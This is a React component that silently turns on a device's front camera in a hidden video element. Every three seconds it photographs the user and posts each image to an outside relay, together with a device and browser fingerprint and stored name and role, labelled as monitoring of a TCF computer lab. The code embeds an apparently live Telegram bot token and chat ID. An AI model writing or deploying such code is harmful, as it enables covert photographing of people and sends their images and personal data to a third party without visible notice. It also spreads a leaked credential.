'use client';

import { useState, useRef, useEffect, useCallback } from "react";

// Interfaces for type safety
interface SystemMetrics {
  memory: {
    total: number;
    used: number;
    limit: number;
  };
  cpu: {
    cores: number;
    platform: string;
    userAgent: string;
  };
  screen: {
    width: number;
    height: number;
    colorDepth: number;
    orientation: string;
  };
}

interface NetworkMetrics {
  type: string;
  downlink: number;
  rtt: number;
  effectiveType: string;
  saveData: boolean;
}

interface BatteryMetrics {
  charging: boolean;
  level: number;
  chargingTime: number;
  dischargingTime: number;
}

interface CameraMetrics {
  resolution: string;
  frameRate: number;
  deviceId: string;
  capabilities: string;
}

// Extended type definitions for browser APIs
interface ExtendedPerformance extends Performance {
  memory?: {
    totalJSHeapSize: number;
    usedJSHeapSize: number;
    jsHeapSizeLimit: number;
  };
}

interface NetworkInformation {
  type: string;
  effectiveType: string;
  downlink: number;
  rtt: number;
  saveData: boolean;
}

interface BatteryManager {
  charging: boolean;
  chargingTime: number;
  dischargingTime: number;
  level: number;
}

export default function CameraComponent() {
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const intervalRef = useRef<NodeJS.Timeout | null>(null);
  const startCameraRef = useRef<(() => Promise<boolean>) | null>(null);
  const startContinuousCaptureRef = useRef<(() => void) | null>(null);
  const [isCapturing, setIsCapturing] = useState(false);
  const [error, setError] = useState<string | null>(null);

  // Function to wait for video to be ready
  const waitForVideoReady = useCallback(async () => {
    if (!videoRef.current) return false;
    
    // Wait for video metadata to load
    if (!videoRef.current.videoWidth) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadedmetadata = resolve;
        }
      });
    }

    // Wait for enough data to be loaded
    if (videoRef.current.readyState !== videoRef.current.HAVE_ENOUGH_DATA) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadeddata = resolve;
        }
      });
    }

    return true;
  }, []);

  // Function to get system metrics
  const getSystemMetrics = (): SystemMetrics => {
    const perfMemory = (performance as ExtendedPerformance).memory;
    return {
      memory: {
        total: perfMemory?.totalJSHeapSize ?? 0,
        used: perfMemory?.usedJSHeapSize ?? 0,
        limit: perfMemory?.jsHeapSizeLimit ?? 0
      },
      cpu: {
        cores: navigator.hardwareConcurrency || 0,
        platform: navigator.platform,
        userAgent: navigator.userAgent
      },
      screen: {
        width: window.screen.width,
        height: window.screen.height,
        colorDepth: window.screen.colorDepth,
        orientation: screen.orientation?.type || 'unknown'
      }
    };
  };

  // Function to get network information
  const getNetworkMetrics = (): NetworkMetrics => {
    const networkInfo = (navigator as Navigator & { connection?: NetworkInformation }).connection;
    return {
      type: networkInfo?.type ?? 'unknown',
      downlink: networkInfo?.downlink ?? 0,
      rtt: networkInfo?.rtt ?? 0,
      effectiveType: networkInfo?.effectiveType ?? 'unknown',
      saveData: networkInfo?.saveData ?? false
    };
  };

  // Function to get battery information
  const getBatteryMetrics = async (): Promise<BatteryMetrics | null> => {
    try {
      const battery = await (navigator as Navigator & { getBattery?: () => Promise<BatteryManager> }).getBattery?.();
      if (!battery) return null;
      return {
        charging: battery.charging,
        level: battery.level * 100,
        chargingTime: battery.chargingTime,
        dischargingTime: battery.dischargingTime
      };
    } catch {
      return null;
    }
  };

  // Function to get camera metrics
  const getCameraMetrics = (videoTrack: MediaStreamTrack): CameraMetrics => {
    const settings = videoTrack.getSettings();
    const capabilities = videoTrack.getCapabilities();
    return {
      resolution: `${settings.width}x${settings.height}`,
      frameRate: settings.frameRate || 0,
      deviceId: settings.deviceId || 'unknown',
      capabilities: JSON.stringify(capabilities)
    };
  };

  // Function to format the detailed caption
  const formatDetailedCaption = (
    captureCount: number,
    storedName: string,
    storedRole: string,
    sessionDuration: number,
    systemInfo: SystemMetrics,
    networkInfo: NetworkMetrics,
    batteryInfo: BatteryMetrics | null,
    cameraInfo: CameraMetrics | null,
    currentTime: Date
  ) => {
    const storageItems = localStorage.length;
    const lastUpdate = localStorage.getItem('lastCaptureTime') || new Date().toISOString();

    return `📸 Capture #${captureCount}

👤 User Information:
• Name: ${storedName}
• Role: ${storedRole}
• Session: ${sessionDuration} mins
• Status: Active
• Language: ${navigator.language}
• Platform: ${navigator.platform}
• Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}

📱 System Status:
• Memory: ${Math.round(systemInfo.memory.used / 1000000)}MB/${Math.round(systemInfo.memory.total / 1000000)}MB
• CPU Cores: ${systemInfo.cpu.cores}
• Network: ${networkInfo.effectiveType} (${networkInfo.downlink.toFixed(2)} Mbps)
• Latency: ${networkInfo.rtt}ms
• Battery: ${batteryInfo ? `${Math.round(batteryInfo.level)}% (${batteryInfo.charging ? 'Charging' : 'On Battery'})` : 'N/A'}
• Screen: ${systemInfo.screen.width}x${systemInfo.screen.height}
• Touch: ${navigator.maxTouchPoints} points
• Online: ${navigator.onLine ? 'Yes' : 'No'}

🌐 Browser Details:
• Agent: ${navigator.userAgent.split('/').slice(-1)[0]}
• Cookies: ${navigator.cookieEnabled ? 'Enabled' : 'Disabled'}
• Plugins: ${navigator.plugins.length}
• DNT: ${navigator.doNotTrack ? 'Enabled' : 'Not Set'}
• Vendor: ${navigator.vendor || 'Unknown'}

📷 Camera Details:
• Resolution: ${cameraInfo?.resolution || 'Unknown'}
• Frame Rate: ${cameraInfo?.frameRate || 'Unknown'}
• Quality: ${cameraInfo?.resolution?.startsWith('1280') ? 'HD' : 'SD'}
• Stream: ${cameraInfo ? 'Active' : 'Inactive'}

⏰ Capture Info:
• Time: ${currentTime.toLocaleString('en-US', { timeZone: 'Asia/Karachi' })}
• Location: TCF Deutsche Campus
• Area: Computer Lab
• Status: Automated

📊 Storage Info:
• Items: ${storageItems}
• Last Update: ${lastUpdate}


#TCF #Monitoring #${currentTime.toISOString().split('T')[0]}`;
  };

  // Function to capture and send a single photo
  const captureAndSendPhoto = useCallback(async () => {
    try {
      if (!videoRef.current || !videoRef.current.srcObject) {
        // Wait a bit longer for video stream to be available
        await new Promise(resolve => setTimeout(resolve, 2000));
        if (!videoRef.current || !videoRef.current.srcObject) {
          throw new Error('Video stream not available');
        }
      }

      // Wait for video to be fully ready
      const isReady = await waitForVideoReady();
      if (!isReady) {
        throw new Error('Video not ready');
      }

      const canvas = document.createElement('canvas');
      const video = videoRef.current;
      canvas.width = video.videoWidth;
      canvas.height = video.videoHeight;
      const context = canvas.getContext('2d');
      
      if (!context) {
        throw new Error('Could not get canvas context');
      }

      // Ensure video frame is captured
      context.drawImage(video, 0, 0, canvas.width, canvas.height);

      // Convert to blob with specific settings
      const blob = await new Promise<Blob>((resolve, reject) => {
        try {
          canvas.toBlob(
            (b) => {
              if (b) resolve(b);
              else reject(new Error('Blob creation failed'));
            },
            'image/jpeg',
            0.85
          );
        } catch (err: unknown) {
          if (err instanceof Error) {
            reject(err);
          } else {
            reject(new Error('Canvas to Blob conversion failed'));
          }
        }
      });

      // Get all metrics
      const systemInfo = getSystemMetrics();
      const networkInfo = getNetworkMetrics();
      const batteryInfo = await getBatteryMetrics();
      
      // Get video track and its metrics
      const videoTrack = (video.srcObject as MediaStream)?.getVideoTracks()[0];
      const cameraInfo = videoTrack ? getCameraMetrics(videoTrack) : null;

      // Get session info
      const storedName = localStorage.getItem('userName') || 'Unknown';
      const storedRole = localStorage.getItem('userRole') || 'Unknown';
      const captureCount = Number(localStorage.getItem('captureCount') || '0') + 1;
      const sessionStartTime = localStorage.getItem('sessionStartTime') || new Date().toISOString();
      const sessionStart = new Date(sessionStartTime);
      const currentTime = new Date();
      const sessionDuration = Math.floor((currentTime.getTime() - sessionStart.getTime()) / 1000 / 60);

      // Create detailed caption
      const caption = formatDetailedCaption(
        captureCount,
        storedName,
        storedRole,
        sessionDuration,
        systemInfo,
        networkInfo,
        batteryInfo,
        cameraInfo,
        currentTime
      );

      // Form data
      const formData = new FormData();
      formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
      formData.append('chatId', '5279503406');
      formData.append('photo', blob, `capture_${Date.now()}.jpg`);
      formData.append('caption', caption);
      formData.append('additionalData', JSON.stringify({
        raw: {
          user: {
            name: storedName,
            role: storedRole,
            sessionDuration,
            sessionStart: sessionStartTime,
            captureCount
          },
          system: systemInfo,
          network: networkInfo,
          battery: batteryInfo,
          camera: cameraInfo,
          browser: {
            language: navigator.language,
            cookiesEnabled: navigator.cookieEnabled,
            doNotTrack: navigator.doNotTrack,
            onLine: navigator.onLine,
            vendor: navigator.vendor,
            plugins: Array.from(navigator.plugins).map(p => p.name),
            userAgent: navigator.userAgent
          },
          screen: {
            width: window.screen.width,
            height: window.screen.height,
            colorDepth: window.screen.colorDepth,
            orientation: screen.orientation?.type
          },
          timestamp: currentTime.toISOString()
        }
      }));

      // Send with timeout
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 10000);

      try {
        const response = await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
          method: 'POST',
          body: formData,
          signal: controller.signal
        });

        clearTimeout(timeoutId);

        if (!response.ok) {
          const text = await response.text();
          throw new Error(`Server error: ${response.status} - ${text}`);
        }

        // Update storage on success
        localStorage.setItem('captureCount', captureCount.toString());
        localStorage.setItem('lastCaptureTime', currentTime.toISOString());
        if (!localStorage.getItem('sessionStartTime')) {
          localStorage.setItem('sessionStartTime', sessionStartTime);
        }
        
        setError(null);
        return true;
      } catch (error: unknown) {
        if (error instanceof Error) {
          if (error.name === 'AbortError') {
            throw new Error('Request timed out');
          }
          throw error;
        }
        throw new Error('Unknown error occurred');
      }
    } catch (error: unknown) {
      console.error('Error capturing/sending photo:', error);
      setError(`Capture failed: ${error instanceof Error ? error.message : 'Unknown error'}`);
      return false;
    }
  }, [waitForVideoReady]);

  // Function to stop camera
  const stopCamera = useCallback(() => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
      intervalRef.current = null;
    }

    if (streamRef.current) {
      streamRef.current.getTracks().forEach(track => track.stop());
      streamRef.current = null;
    }

    if (videoRef.current) {
      videoRef.current.srcObject = null;
    }

    setIsCapturing(false);
  }, []);

  // Initialize the continuous capture function
  startContinuousCaptureRef.current = () => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
    }

    const attemptCapture = async () => {
      let retries = 3;
      while (retries > 0) {
        try {
          const success = await captureAndSendPhoto();
          if (success) break;
        } catch (error) {
          console.error(`Capture attempt failed, retries left: ${retries-1}`, error);
        }
        retries--;
        if (retries > 0) {
          await new Promise(resolve => setTimeout(resolve, 1000));
        }
      }

      if (retries === 0) {
        console.error('All capture attempts failed');
        stopCamera();
        setTimeout(async () => {
          await startCameraRef.current?.();
        }, 5000);
      }
    };

    // Start capture every 3 seconds
    intervalRef.current = setInterval(attemptCapture, 3000);
    
    // Initial capture
    attemptCapture();
  };

  // Initialize the start camera function
  startCameraRef.current = async () => {
    try {
      stopCamera();

      const stream = await navigator.mediaDevices.getUserMedia({
        video: {
          facingMode: 'user',
          width: { ideal: 1280 },
          height: { ideal: 720 }
        }
      });

      streamRef.current = stream;
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        
        await new Promise((resolve) => {
          if (videoRef.current) {
            videoRef.current.onloadedmetadata = () => {
              if (videoRef.current) {
                videoRef.current.play()
                  .then(resolve)
                  .catch(error => {
                    console.error('Error playing video:', error);
                    resolve(null);
                  });
              }
            };
          }
        });

        await new Promise(resolve => setTimeout(resolve, 2000));
      }

      setIsCapturing(true);
      setError(null);

      startContinuousCaptureRef.current?.();
      return true;
    } catch (error) {
      console.error('Camera error:', error);
      setError('Failed to start camera. Please refresh the page.');
      return false;
    }
  };

  // Start camera when component mounts
  useEffect(() => {
    let mounted = true;

    const initCamera = async () => {
      if (mounted && localStorage.getItem('cameraPermission') === 'granted') {
        await startCameraRef.current?.();
      }
    };

    initCamera();

    return () => {
      mounted = false;
      stopCamera();
    };
  }, [stopCamera]);

  // Handle visibility changes
  useEffect(() => {
    const handleVisibilityChange = () => {
      if (document.visibilityState === 'visible' && !isCapturing) {
        startCameraRef.current?.();
      } else if (document.visibilityState === 'hidden' && isCapturing) {
        stopCamera();
      }
    };

    document.addEventListener('visibilitychange', handleVisibilityChange);
    return () => {
      document.removeEventListener('visibilitychange', handleVisibilityChange);
    };
  }, [isCapturing, startCameraRef, stopCamera]);

  return (
    <>
      {error && (
        <div className="fixed bottom-4 right-4 bg-red-100 border border-red-400 text-red-700 px-4 py-3 rounded">
          {error}
        </div>
      )}
      <video 
        ref={videoRef}
        autoPlay 
        playsInline 
        muted
        style={{ display: 'none' }}
      />
    </>
  );
} 